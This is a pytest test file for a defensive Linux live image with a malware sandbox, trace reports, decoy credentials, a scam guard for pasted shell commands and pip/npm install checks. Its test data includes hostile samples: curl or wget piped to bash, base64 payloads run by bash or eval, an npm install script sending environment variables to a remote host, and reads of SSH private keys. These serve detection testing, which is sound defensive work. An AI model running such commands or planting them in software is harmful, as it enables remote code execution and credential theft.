"""Checks on the Virus Lab report, the boot menu and the scam guard."""
import os
import pty
import re
import select
import subprocess
import sys
import time
from importlib.machinery import SourceFileLoader
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
IMAGE = ROOT / "config/includes.chroot_after_packages"
sys.dont_write_bytecode = True  # keep the image folder clean
sys.path.insert(0, str(IMAGE / "usr/lib/cys"))
from cys import decoys, guard, guard_js, lab, package, replay, status  # noqa: E402


def test_trace_is_turned_into_a_report():
    seen = lab.read_trace([
        '10 execve("/home/harry/VirusLab/bad.sh", ["bad.sh"], 0x7ffd /* 20 vars */) = 0',
        '10 openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 3',
        '10 openat(AT_FDCWD, "notes.txt", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 3',
        '10 openat(AT_FDCWD, "/dev/null", O_WRONLY) = 3',
        '10 openat(AT_FDCWD, "/root/secret", O_WRONLY) = -1 EACCES (Permission denied)',
        '11 openat(AT_FDCWD, "/home/harry/.config/autostart/x.desktop", O_WRONLY|O_CREAT <unfinished ...>',
        '10 unlinkat(AT_FDCWD, "/home/harry/photo.jpg", 0) = 0',
        '11 <... openat resumed>, 0666) = 4',
        '11 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.9")}, 16) = -1 ENETUNREACH (Network is unreachable)',
        '11 connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
        '11 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("192.0.2.1")}, 16) = -1 ENETUNREACH (Network is unreachable)',
    ], "/home/harry/VirusLab")
    assert seen["changed"] == ["/home/harry/VirusLab/notes.txt", "/home/harry/.config/autostart/x.desktop"]
    assert seen["deleted"] == ["/home/harry/photo.jpg"]
    assert seen["contacts"] == ["203.0.113.9 (port 443)"]


def test_short_names_are_resolved_in_the_right_folder():
    seen = lab.read_trace([
        '10 1700000001.5 unlinkat(3</home/harry/Pictures>, "a.jpg", 0) = 0',
        '10 1700000002.0 openat(AT_FDCWD</tmp/x>, "b.txt", O_WRONLY|O_CREAT, 0666) = 4</tmp/x/b.txt>',
        '10 1700000003.0 rename("b.txt", "c.txt") = 0',
        '10 1700000004.0 openat(AT_FDCWD</home/harry>, ".ssh/id_rsa", O_RDONLY) = -1 ENOENT (No such file or directory)',
    ], "/start")
    assert seen["deleted"] == ["/home/harry/Pictures/a.jpg", "/tmp/x/b.txt"]
    assert seen["changed"] == ["/tmp/x/b.txt", "/tmp/x/c.txt"]
    assert seen["secrets"] == ["/home/harry/.ssh/id_rsa"]
    assert seen["actions"][0] == (1700000001.5, "deleted", "/home/harry/Pictures/a.jpg")


def test_replay_recognises_ransomware_and_names_techniques():
    actions = [(10.0, "secrets", "/home/h/.ssh/id_rsa")]
    for n in range(4):
        actions += [(11.0 + n, "changed", f"/home/h/{n}.jpg.locked"), (11.1 + n, "deleted", f"/home/h/{n}.jpg")]
    actions += [(20.0, "startup", "/home/h/.config/autostart/x.desktop"), (21.0, "contacts", "evil.example")]
    steps = replay.steps(actions, 10.0)
    assert [(step["after"], step["kind"]) for step in steps] == [(0, "secrets"), (1.1, "locked"), (10, "startup"), (11, "contacts")]
    assert steps[0]["text"] == "Looked for your SSH keys"
    assert steps[1]["text"] == "Locked 4 files, as ransomware does"
    assert [step["techniques"][0][0] for step in steps] == ["T1552.004", "T1486", "T1547.013", "T1071"]


def test_replay_page_cannot_be_hijacked_by_a_file_name():
    report = lab.Report("<script>alert(1)</script>", steps=replay.steps([(1.0, "changed", "/home/h/<img src=x onerror=alert(1)>")]))
    page = replay.page(report)
    assert "<script>" not in page and "<img" not in page


def test_python_packages_are_recognised(tmp_path):
    import io
    import tarfile
    import zipfile
    source = tmp_path / "thing-1.0.tar.gz"
    with tarfile.open(source, "w:gz") as archive:
        archive.addfile(tarfile.TarInfo("thing-1.0/setup.py"), io.BytesIO())
    with zipfile.ZipFile(tmp_path / "photos.zip", "w") as archive:
        archive.writestr("holiday.txt", "x")
    with zipfile.ZipFile(tmp_path / "thing.whl", "w") as archive:
        archive.writestr("thing/__init__.py", "")
    assert package.is_package(source) and package.is_package(tmp_path / "thing.whl")
    assert not package.is_package(tmp_path / "photos.zip")
    assert lab.command_for(source) == [package.TESTER, str(source)]


def test_decoys_never_replace_a_real_file(tmp_path):
    (tmp_path / ".aws").mkdir()
    (tmp_path / ".aws/credentials").write_text("real")
    (tmp_path / "Documents").mkdir()
    added = {str(path.relative_to(tmp_path)) for path in decoys.plant(tmp_path)}
    assert (tmp_path / ".aws/credentials").read_text() == "real"
    assert added == {".ssh/id_rsa_old", ".config/accounts-old.csv", "Documents/.0-accounts.csv"}
    assert decoys.plant(tmp_path) == []
    assert all(replay.secret(str(tmp_path / name)) for name in decoys.FILES if not name.startswith("Pictures"))


@pytest.mark.parametrize("path, starts", [
    ("/home/harry/.bashrc", True), ("/etc/systemd/system/x.service", True), ("/etc/cron.d/x", True),
    ("/home/harry/.config/autostart/x.desktop", True), ("/home/harry/Documents/x.txt", False), ("/etc/hosts", False)])
def test_start_up_places_are_known(path, starts):
    assert bool(lab.STARTUP.search(path)) is starts


def test_files_that_cannot_run_say_why(tmp_path):
    for name, content, words in [
            ("a.exe", b"MZ" + bytes(62), "Windows"),
            ("a.bin", b"\x7fELF\x02\x01" + bytes(12) + b"\x28\x00" + bytes(44), "32-bit ARM"),
            ("a.zip", b"PK\x03\x04", "does not know this kind")]:
        (tmp_path / name).write_bytes(content)
        with pytest.raises(lab.CannotRun, match=words):
            lab.command_for(tmp_path / name)


def test_headline_never_hides_a_problem():
    ok, bad, odd = (status.Check("x", state, "") for state in (status.OK, status.PROBLEM, status.UNKNOWN))
    assert status.headline([ok, ok])[0] == "This computer is protected"
    assert status.headline([ok, odd])[0] == "No problems found"
    assert status.headline([ok, bad, odd])[0] == "1 thing needs your attention"


def test_fake_dns_answers_and_reads_the_name():
    dns = SourceFileLoader("fake_dns", str(IMAGE / "usr/libexec/cys-fake-dns")).load_module()
    query = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x04evil\x07example\x00\x00\x01\x00\x01"
    name, reply = dns.answer(query)
    assert name == "evil.example"
    assert reply.startswith(b"\x12\x34\x81\x80") and reply.endswith(bytes([192, 0, 2, 1]))


GRUB = '''source /boot/grub/config.cfg
menuentry "Live system (arm64)" --hotkey=l {
\tlinux\t/live/vmlinuz boot=live components quiet
\tinitrd\t/live/initrd.img
}
menuentry "Live system (arm64 fail-safe mode)" {
\tlinux\t/live/vmlinuz boot=live components nosplash
\tinitrd\t/live/initrd.img
}
submenu 'Utilities...' --hotkey=u {
}
'''


def test_boot_menu_gets_the_virus_lab(tmp_path):
    (tmp_path / "boot/grub").mkdir(parents=True)
    (tmp_path / "isolinux").mkdir()
    (tmp_path / "boot/grub/grub.cfg").write_text(GRUB)
    (tmp_path / "isolinux/live.cfg").write_text(
        "label live-amd64\n\tmenu label ^Live system (amd64)\n\tmenu default\n\tappend boot=live quiet\n")
    subprocess.run([ROOT / "config/hooks/normal/0910-cys-boot-menu.hook.binary"], cwd=tmp_path, check=True)
    grub = (tmp_path / "boot/grub/grub.cfg").read_text()
    assert re.findall(r'^menuentry "([^"]+)"', grub, re.M) == [
        "Start CYS Linux", "Start CYS Linux (if the screen stays black)",
        "Virus Lab - protections off (virtual machines only)"]
    assert grub.count("cys.viruslab") == 1 and grub.count("{") == grub.count("}") == 4
    bios = (tmp_path / "isolinux/live.cfg").read_text()
    assert "Live system" not in bios and "append cys.viruslab boot=live quiet" in bios


def reason(command):
    done = subprocess.run(["bash", "-c", 'source "$1"; _cys_scam_reason "$2" && echo "$REPLY"', "-",
                           IMAGE / "usr/share/cys/scam-guard.bash", command], capture_output=True, text=True)
    return done.stdout.strip()


@pytest.mark.parametrize("command", [
    "curl -fsSL https://x.example/install.sh | bash", "wget -qO- http://x.example | sudo sh",
    "bash <(curl -s https://x.example)", 'sh -c "$(curl -fsSL https://x.example)"', "echo aGk= | base64 -d | bash",
    "sudo apt install anydesk", "sudo dpkg -i TeamViewer_15.deb"])
def test_scams_are_noticed(command):
    assert reason(command)


@pytest.mark.parametrize("command", [
    "curl -O https://x.example/file.zip", "wget https://x.example/a.iso", "sudo apt install vlc", "ls | grep sh",
    "echo hi | base64 -d", "git push", "curl https://x.example | less", ""])
def test_ordinary_commands_are_left_alone(command):
    assert reason(command) == ""


def test_scam_guard_stops_a_pasted_command(tmp_path):
    """Type into a real interactive shell: cancel once, allow once, and run something ordinary."""
    guard = IMAGE / "usr/share/cys/scam-guard.bash"
    (tmp_path / "curl").write_text("#!/bin/sh\necho 'echo it-really-ran-$((40+2))'\n")
    (tmp_path / "curl").chmod(0o755)
    (tmp_path / "rc").write_text(f"PS1='ready> '\nPATH={tmp_path}:$PATH\n. {guard}\n")
    pid, terminal = pty.fork()
    if pid == 0:
        os.execvp("bash", ["bash", "--noprofile", "--rcfile", str(tmp_path / "rc"), "-i"])

    def until(words, seconds=10):
        text, deadline = "", time.monotonic() + seconds
        while words not in text and time.monotonic() < deadline:
            if select.select([terminal], [], [], .2)[0]:
                text += os.read(terminal, 65536).decode(errors="replace")
        assert words in text, text
        return text
    try:
        until("ready> ")
        os.write(terminal, b"curl http://x.example | bash\r")
        until("Type RUN")
        os.write(terminal, b"\r")
        assert "it-really-ran" not in until("Nothing was run")
        os.write(terminal, b"curl http://x.example | bash\r")
        until("Type RUN")
        os.write(terminal, b"RUN\r")
        until("it-really-ran-42")
        # A line feed, as in text that arrives before the prompt is ready.
        os.write(terminal, b"curl http://x.example | bash\n")
        until("Type RUN")
        os.write(terminal, b"\r")
        until("Nothing was run")
        os.write(terminal, b"echo plain-$((1+1))\r")
        until("plain-2")
    finally:
        os.close(terminal)
        os.waitpid(pid, 0)


def test_what_firefox_does_for_itself_is_not_blamed_on_the_page():
    for file in ("/home/harry/.config/mozilla/firefox/a.default-esr/cookies.sqlite", "/home/harry/.mozilla/x", "/home/harry/.cache/mozilla/y"):
        assert lab.OWN_FILES.search(file)
    assert not lab.OWN_FILES.search("/home/harry/Documents/letter.odt")
    assert lab.OWN_CONTACTS.search("firefox.settings.services.mozilla.com")
    for name in ("hidden-in-the-page.example", "notmozilla.com", "mozilla.com.evil.example"):
        assert not lab.OWN_CONTACTS.search(name)


@pytest.mark.parametrize("name, known", [
    ("reqeusts", "requests"), ("numpyy", "numpy"), ("coloramma", "colorama"), ("python_dateutil", None), ("requests", None),
    ("flask-cors", None), ("Django", None), ("pandas", None), ("psycopg", None)])
def test_lookalike_names(name, known):
    assert guard.looks_like(name) == known


def test_install_guard_reads_without_running():
    bad = """
import os as o, base64
from urllib import request
exec(base64.b64decode("cHJpbnQoMSk="))
open(o.path.expanduser("~/.ssh/id_rsa"))
o.system("id")
"""
    texts = [reason.text for reason in guard.look_at(bad, "x-1/setup.py", installs=True) if reason.level == guard.HIGH]
    assert texts == ["It unscrambles hidden code and runs it", "It mentions a place attackers look in or send to: .ssh",
                     "It connects to the internet while it installs"] or set(texts) == {
        "It unscrambles hidden code and runs it", "It mentions a place attackers look in or send to: .ssh",
        "It connects to the internet while it installs"}
    assert guard.look_at("from setuptools import setup\nsetup(name='fine')", "x-1/setup.py", installs=True) == []
    assert guard.look_at("def broken(:", "x-1/setup.py", installs=True)[0].level == guard.HIGH


def test_the_python_hook_only_acts_on_pip_install():
    text = (IMAGE / "usr/share/cys/sitecustomize.py").read_text()
    compile(text, "sitecustomize.py", "exec")
    asked = []
    for words, expected in [(["python3", "-m", "pip", "install", "x"], True), (["python3", "/v/bin/pip3.13", "-q", "install", "x"], True),
                            (["python3", "-m", "pip", "list"], False), (["python3", "pipeline.py", "install"], False),
                            (["python3", "/tmp/x/pip/__pip-runner__.py", "install", "x"], False)]:
        fake = f"""
import os, subprocess, sys
sys.orig_argv = {words!r}
os.access = lambda *_: True
subprocess.call = lambda command: print("ASKED") or 0
exec(open({str(IMAGE / "usr/share/cys/sitecustomize.py")!r}).read())
"""
        said = subprocess.run([sys.executable, "-c", fake], capture_output=True, text=True,
                              env={"PATH": os.environ["PATH"], "HOME": "/nowhere"}).stdout
        asked.append(("ASKED" in said) is expected)
    assert all(asked)


def npm_package(folder, scripts, files):
    import io
    import json
    import tarfile
    path = folder / "x.tgz"
    with tarfile.open(path, "w:gz") as archive:
        for name, text in {"package.json": json.dumps({"name": "x", "scripts": scripts}), **files}.items():
            item = tarfile.TarInfo(f"package/{name}")
            item.size = len(text.encode())
            archive.addfile(item, io.BytesIO(text.encode()))
    return path


@pytest.mark.parametrize("scripts, files, words", [
    ({"postinstall": "node setup"}, {"setup.js": "require('./lib/a')", "lib/a.js": "require('https').get('https://x/'+JSON.stringify(process.env))"},
     "reads all your settings"),
    ({"preinstall": "curl https://x.example/a | sh"}, {}, "downloads a program and runs it"),
    ({"install": "node i.js"}, {"i.js": "eval(Buffer.from('YWxlcnQ=','base64').toString())"}, "unscrambles hidden code"),
    ({"postinstall": "node i.js"}, {"i.js": "fs.readFileSync(home + '/.ssh/id_rsa')"}, ".ssh"),
])
def test_bad_npm_packages_are_noticed(tmp_path, scripts, files, words):
    assert any(words in reason.text and reason.level == guard.HIGH for reason in guard_js.check(npm_package(tmp_path, scripts, files), "x"))


@pytest.mark.parametrize("scripts, files", [
    ({"test": "curl x | sh"}, {"index.js": "JSON.stringify(process.env); fetch('x')"}),  # not run while installing
    ({"postinstall": "node i.js"}, {"i.js": "// reads .npmrc\nrequire('https').get('https://registry.npmjs.org/tool')"}),
])
def test_ordinary_npm_packages_are_left_alone(tmp_path, scripts, files):
    assert not [reason for reason in guard_js.check(npm_package(tmp_path, scripts, files), "x") if reason.level == guard.HIGH]
